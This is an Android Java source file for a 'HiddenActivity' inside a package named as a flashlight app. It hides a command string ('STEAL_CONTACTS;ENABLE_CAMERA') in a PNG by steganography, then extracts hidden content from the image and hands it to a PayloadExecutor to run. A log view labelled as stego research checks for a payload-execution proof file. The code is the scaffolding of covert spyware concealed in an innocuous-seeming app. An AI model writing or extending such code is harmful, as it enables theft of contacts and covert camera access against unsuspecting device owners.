package com.example.flashlight;

import android.graphics.Bitmap;
import android.graphics.Color;
import android.os.Bundle;
import android.os.Environment;
import android.widget.Button;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import java.io.File;

public class HiddenActivity extends AppCompatActivity {

    private TextView tvStatus;
    private TextView tvLog;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_hidden);

        tvStatus = findViewById(R.id.tvStatus);
        tvLog = findViewById(R.id.tvLog);
        Button btnCreate = findViewById(R.id.btnCreatePayload);
        Button btnExtract = findViewById(R.id.btnExtract);

        btnCreate.setOnClickListener(v -> createTestStegoImage());
        btnExtract.setOnClickListener(v -> simulateExtraction());

        updateLogs();
    }

    private void createTestStegoImage() {
        try {
            Bitmap bitmap = Bitmap.createBitmap(500, 500, Bitmap.Config.ARGB_8888);
            bitmap.eraseColor(Color.BLUE);

            File dir = getExternalFilesDir(null);
            File outputFile = new File(dir, "stego_test.png");
            
            String payload = "STEAL_CONTACTS;ENABLE_CAMERA";
            boolean success = StegoEngine.embedPayload(bitmap, payload, outputFile.getAbsolutePath());

            if (success) {
                tvStatus.setText("Status: Created " + outputFile.getName());
                appendLog("Created stego image at: " + outputFile.getAbsolutePath());
                Toast.makeText(this, "Created: " + outputFile.getName(), Toast.LENGTH_SHORT).show();
            } else {
                tvStatus.setText("Status: Creation failed");
            }
        } catch (Exception e) {
            appendLog("Error: " + e.getMessage());
        }
    }

    private void simulateExtraction() {
        File dir = getExternalFilesDir(null);
        File stegoFile = new File(dir, "stego_test.png");

        if (!stegoFile.exists()) {
            Toast.makeText(this, "Create stego image first!", Toast.LENGTH_SHORT).show();
            return;
        }

        tvStatus.setText("Status: Extracting...");
        
        new Thread(() -> {
            android.graphics.Bitmap bitmap = android.graphics.BitmapFactory.decodeFile(stegoFile.getAbsolutePath());
            String extracted = StegoEngine.extractPayload(bitmap);
            
            runOnUiThread(() -> {
                if (extracted != null) {
                    appendLog("Extracted: " + extracted);
                    if (extracted.contains("PAYLOAD:")) {
                        String payload = extracted.substring(extracted.indexOf("PAYLOAD:") + 8);
                        new PayloadExecutor(this).execute(payload);
                        tvStatus.setText("Status: Payload Executed");
                    } else {
                        tvStatus.setText("Status: No payload signature found");
                    }
                } else {
                    tvStatus.setText("Status: Extraction failed");
                }
            });
        }).start();
    }

    private void updateLogs() {
        StringBuilder sb = new StringBuilder();
        sb.append("=== STEGO RESEARCH DEBUG ===\n");
        
        File dir = getExternalFilesDir(null);
        File log = new File(dir, "execution_log.txt");
        sb.append("Log file: ").append(log.exists() ? "EXISTS" : "MISSING").append("\n");
        
        File proof = new File(dir, "PAYLOAD_EXECUTION_PROOF.txt");
        sb.append("Proof file: ").append(proof.exists() ? "EXISTS" : "MISSING").append("\n");
        
        tvLog.setText(sb.toString());
    }

    private void appendLog(String msg) {
        tvLog.append("\n" + msg);
    }
}